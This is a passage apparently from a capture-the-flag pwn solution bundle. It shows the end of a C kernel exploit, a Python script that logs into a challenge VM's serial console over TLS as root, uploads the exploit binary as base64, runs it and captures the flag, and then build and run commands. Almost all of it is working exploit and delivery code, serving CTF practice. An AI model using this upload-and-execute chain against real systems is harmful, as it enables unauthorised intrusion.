    outl(iob + 0x00, 0);
    puts_("trigger returned?!\n");
    sc(60, 2, 0, 0, 0, 0, 0);
    for (;;) {}
}
```

### `remote_exp.py`

```python
#!/usr/bin/env python3
"""Remote runner: connect to CCB pwn endpoint (TLS), login root on serial console, upload exp, capture /flag."""
import socket, ssl, sys, time, select, base64, os

HOST = sys.argv[1] if len(sys.argv) > 1 else 'HOST'
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 9999
BIN = sys.argv[3] if len(sys.argv) > 3 else 'exp'
TIMEOUT = float(sys.argv[4]) if len(sys.argv) > 4 else 120.0
# Usage: python remote_exp.py HOST 9999 exp 180   (delivery copy: no live target baked in)
HERE = os.path.dirname(os.path.abspath(__file__))
os.makedirs(os.path.join(HERE, 'out'), exist_ok=True)
logpath = os.path.join(HERE, 'out', 'remote.log')
log = open(logpath, 'wb')
buf = bytearray()
eof = {'v': False}

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
raw = socket.create_connection((HOST, PORT), timeout=20)
s = ctx.wrap_socket(raw, server_hostname=HOST)
s.setblocking(False)

def read_some(wait=0.2):
    if eof['v']:
        return b''
    r, _, x = select.select([s], [], [], wait)
    if not r:
        return b''
    try:
        d = s.recv(65536)
    except (ssl.SSLWantReadError, ssl.SSLWantWriteError, BlockingIOError):
        return b''
    except Exception as e:
        print('[remote] recv error', repr(e)); eof['v'] = True; return b''
    if not d:
        eof['v'] = True
        return b''
    buf.extend(d); log.write(d); log.flush()
    return d

def send(b):
    if isinstance(b, str): b = b.encode()
    s.sendall(b)

def wait_for(needle, timeout, start=0):
    if isinstance(needle, str): needle = needle.encode()
    end = time.time() + timeout
    while time.time() < end:
        if needle in bytes(buf[start:]):
            return True
        d = read_some(0.2)
        if not d and eof['v']:
            return needle in bytes(buf[start:])
    return False

def drain(sec):
    end = time.time() + sec
    while time.time() < end:
        if eof['v']: break
        read_some(0.05)

t0 = time.time()
try:
    ok = wait_for(b'login:', 120)
    print('[remote] login prompt:', ok, 'after', round(time.time()-t0,1), 's bytes', len(buf), flush=True)
    if not ok:
        print('[remote] tail:', bytes(buf[-1000:]))
        raise SystemExit(1)
    drain(0.3); send('root\n')
    ok = wait_for(b'localhost:~#', 40, start=max(0, len(buf)-2000))
    print('[remote] shell prompt:', ok, flush=True)
    if not ok:
        print('[remote] tail:', bytes(buf[-1000:])); raise SystemExit(1)
    drain(0.2); send('stty -echo\n'); drain(0.3)
    data = open(os.path.join(HERE, BIN), 'rb').read()
    b64 = base64.b64encode(data).decode()
    lines = [b64[i:i+76] for i in range(0, len(b64), 76)]
    mark = len(buf)
    send("cat > /tmp/g.b64 <<'EOF'\n")
    for ln in lines:
        send(ln + '\n')
        time.sleep(0.003)
    send('EOF\n')
    ok = wait_for(b'localhost:~#', 30, start=mark)
    print('[remote] upload done:', ok, 'bytes', len(data), 'elapsed', round(time.time()-t0,1), flush=True)
    send('base64 -d /tmp/g.b64 > /tmp/g; chmod +x /tmp/g; /tmp/g; echo RC=$?\n')
    end = time.time() + TIMEOUT
    last_data = time.time()
    while time.time() < end and not eof['v']:
        d = read_some(0.2)
        if d: last_data = time.time()
        data_now = bytes(buf)
        if b'FLAG_END' in data_now and time.time() - last_data > 0.3:
            drain(0.8); break
        if b'RC=' in data_now and time.time() - last_data > 1.0:
            break
    print('[remote] finished elapsed', round(time.time()-t0,1), 'eof=', eof['v'], flush=True)
except SystemExit:
    raise
except Exception as e:
    print('[remote] exception', repr(e))
finally:
    try: log.close()
    except Exception: pass
    try: s.close()
    except Exception: pass

data = bytes(buf)
i = data.find(b'EXP_BEGIN')
if i < 0: i = max(0, len(data) - 6000)
print('===== OUTPUT FROM', i, '=====')
print(data[i:].decode('utf-8', 'replace')[:30000])
print('===== LOG', logpath, 'total', len(data), '=====')
```

### 命令清单

```powershell
gcc -nostdlib -static -no-pie -Os -s -fno-stack-protector -fno-builtin -ffreestanding -fno-tree-loop-distribute-patterns -Wl,-e,_start -o exp exp.c
python remote_exp.py HOST 9999 exp 180
```

### 依赖

- python 3.14（本机 3.14.6）
